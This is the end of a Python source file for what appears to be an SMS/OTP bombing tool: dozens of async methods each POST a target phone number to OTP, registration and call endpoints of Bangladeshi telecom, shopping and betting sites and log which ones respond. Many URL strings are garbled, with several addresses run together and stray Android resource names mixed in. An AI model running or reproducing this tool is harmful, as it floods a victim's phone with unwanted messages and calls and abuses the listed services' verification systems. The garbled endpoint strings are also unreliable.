                await self.log_event("API_API_NEW_169 - mybdjobs.bdjobs.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_169 - mybdjobs.bdjobs.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_170(self):
        target = self.target
        url = "https://npapigwnew.nobopay.com/api/v2/tp/registration/otp/send*https://offers.sindabad.com/api/mobile-otphttps://osudpotro.comhttps://osudpotro.com/https://othoba.com)https://othoba.com/register?returnUrl=2F)https://othoba.com/register?returnurl=2FEhttps://othoba.com/registerresult/5?returnUrl=2F&phoneNumber=phonehttps://otithee.comhttps://otithee.com/(https://otp-backend.fly.dev/api/otp/sendhttps://pbs.com.bdhttps://pbs.com.bd/;https://phonebill.btcl.com.bd/api/ecare/anonym/sendOTP.json:https://prod-services.toffeelive.com/sms/v1/subscriber/otp=https://prod-services.toffeelive.com/sms/v1/subscriber/signup5https://prod.saralifestyle.com/api/Master/SendTokenV1https://proiojon.comhttps://proiojon.com/@https://rakabro.devbd.my.id/api.php?key=VipUser01&number=phonehttps://redx.com.bdhttps://redx.com.bd/2https://regalfurniturebd.com/api/auth/otp-generate.https://regalfurniturebd.com/api/auth/register1https://reseller.circle.com.bd/api/v2/auth/signup9https://rflbestbuy.com/api-frontend/Authenticate/GetToken5https://rflbestbuy.com/api-frontend/Customer/Register@https://rflbestbuy.com/api/login/?lang_code=en&currency_code=BDThttps://sailor.clothinghttps://sailor.clothing/Hhttps://salextra.com.bd/customer/checkusernameavailabilityonregistrationhttps://saralifestyle.comhttps://saralifestyle.com/https://shebaelectronics.co".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_170 - npapigwnew.nobopay.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_170 - npapigwnew.nobopay.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_171(self):
        target = self.target
        url = "https://shebaelectronics.co/https://shikho.comhttps://shikho.com/https://sindabad.comhttps://sindabad.com/6https://sip1.onrender.com/call_random_user?num=phone9https://sipcal1.onrender.com/call_random_user?num=phone".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_171 - shebaelectronics.co", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_171 - shebaelectronics.co", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_172(self):
        target = self.target
        url = "https://smartdeal.com.bd/register/modalhttps://steadfast.com.bd!https://steadfast.com.bd/registerhttps://steadfast.com.bd/register/otpFhttps://storeapi.electronicsbangladesh.com/api/auth/send-otp-for-loginhttps://sundora.com.bdhttps://sundora.com.bd/-https://sundora.com.bd/apps/auth/api/otp/sendhttps://suzuki.com.bd".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_172 - smartdeal.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_172 - smartdeal.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_173(self):
        target = self.target
        url = "https://suzuki.com.bd/signuphttps://t.me/W8TeamsEhttps://tethys.trucklagbe.com/tl_gateway/tl_login/128/checkUserStatushttps://timezonebd.comhttps://timezonebd.com/https://toffeelive.comhttps://toffeelive.com/https://trucklagbe.comhttps://trucklagbe.com/9https://ultimateasiteapi.com/api/forget-customer-password2https://ultimateasiteapi.com/api/register-customer".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_173 - suzuki.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_173 - suzuki.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_174(self):
        target = self.target
        url = "https://visionemporiumbd.com/;https://visionemporiumbd.com/api-frontend/Customer/Registerhttps://volthbd.comhttps://volthbd.com/6https://w8team.top/api/sipcal/call1.php?number=phonehttps://waltonplaza.com.bd.https://waltonplaza.com.bd/api/auth/otp/create+https://waltonplaza.com.bd/auth/phone-login(https://web.tallykhata.com/api/auth/init2https://webapi.robi.com.bd/v1/account/register/otp4https://weblogin.grameenphone.com/backend/api/v1/otp6https://webloginda.grameenphone.com/backend/api/v1/otphttps://win2gain.comhttps://win2gain.com/*https://www.8mbets.net/api/register/verify2https://www.8mbets.net/api/user/new-mobile-request2https://www.8mbets.net/api/user/request-forget-tachttps://www.aarong.comhttps://www.aarong.com/2https://www.aarong.com/api/auth/generate-token-web2https://www.aarong.com/bgd/customer/account/createhttps://www.arogga.comhttps://www.arogga.com/;https://www.bagdoom.com/registration/verification-code-send3https://www.basa18.com/wps/v2/verification/sms/send7https://www.bdstall.com/userRegistration/save_otp_info/".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_174 - visionemporiumbd.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_174 - visionemporiumbd.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_175(self):
        target = self.target
        url = "https://www.bioscopeplus.com/https://www.daktare.com$https://www.daktare.com/login/mobile".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_175 - www.bioscopeplus.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_175 - www.bioscopeplus.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_176(self):
        target = self.target
        url = "https://www.daktare.com/signinhttps://www.deeptoplay.comhttps://www.deeptoplay.com/".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_176 - www.daktare.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_176 - www.daktare.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_177(self):
        target = self.target
        url = "https://www.englishmojabd.com/https://www.esquireelectronicsltd.com&https://www.esquireelectronicsltd.com/.https://www.jayabaji3.com/api/register/confirm5https://www.jayabaji3.com/api/user/new-mobile-request4https://www.jayabaji3.com/api/user/request-login-tachttps://www.khaasfood.com.https://www.khaasfood.com/api/auth/request-otp1https://www.khaasfood.com/wp-admin/admin-ajax.php4https://www.pkluck2.com/wps/verification/sms/noLogin5https://www.pkluck2.com/wps/verification/sms/register".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_177 - www.englishmojabd.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_177 - www.englishmojabd.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_178(self):
        target = self.target
        url = "https://www.robi.com.bd/en/v1https://www.salextra.com.bdLhttps://www.salextra.com.bd/customer/checkusernameavailabilityonregistration2https://www.salextra.com.bd/register?returnUrl=2Fhttps://www.sheba.xyzhttps://www.sheba.xyz/https://www.shwapno.comhttps://www.shwapno.com/,https://www.shwapno.com/api/Auth/AuthSendOtp".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_178 - www.robi.com.bd", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_178 - www.robi.com.bd", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_179(self):
        target = self.target
        url = "https://www.shwapno.com/api/auth+https://www.singerbd.com/api/auth/otp/loginhttps://www.sumashtech.com/".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_179 - www.shwapno.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_179 - www.shwapno.com", False, "Error", fmt=current_api_fmt.get())
            return False

    @smart_api
    async def api_api_new_180(self):
        target = self.target
        url = "https://www.sumashtech.com/api/send-otphttps://www.wafilife.com*https://www.wafilife.com/api/auth/send-otp6https://www.wafilife.com/signin?redirect=2Fmy-accounthuehueOfhyphenationFrequencyhypotii0iatic_arrow_back_black_24ic_clear_black_24ic_clock_black_24dpic_expand_less_22pxic_expand_more_22pxic_keyboard_black_24dpic_m3_chip_checkic_m3_chip_checked_circleic_m3_chip_closeic_mtrl_arrow_circleic_mtrl_checked_circleic_mtrl_chip_checked_blackic_mtrl_chip_checked_circleic_mtrl_chip_close_circleic_search_black_24icon".replace("{phone}", target)
        try:
            async with self.session.post(url, json={"phone": target}, headers=self.get_headers(url), timeout=10) as res:
                res_text = await res.text()
                success = res.status in [200, 201]
                await self.log_event("API_API_NEW_180 - www.sumashtech.com", success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception:
            await self.log_event("API_API_NEW_180 - www.sumashtech.com", False, "Error", fmt=current_api_fmt.get())
            return False

def main_entry():
    """Entry point for the console script."""
    try:
        setup_global_exception_handler()
        asyncio.run(main())
    except KeyboardInterrupt:
        pass

if __name__ == "__main__":
    main_entry()
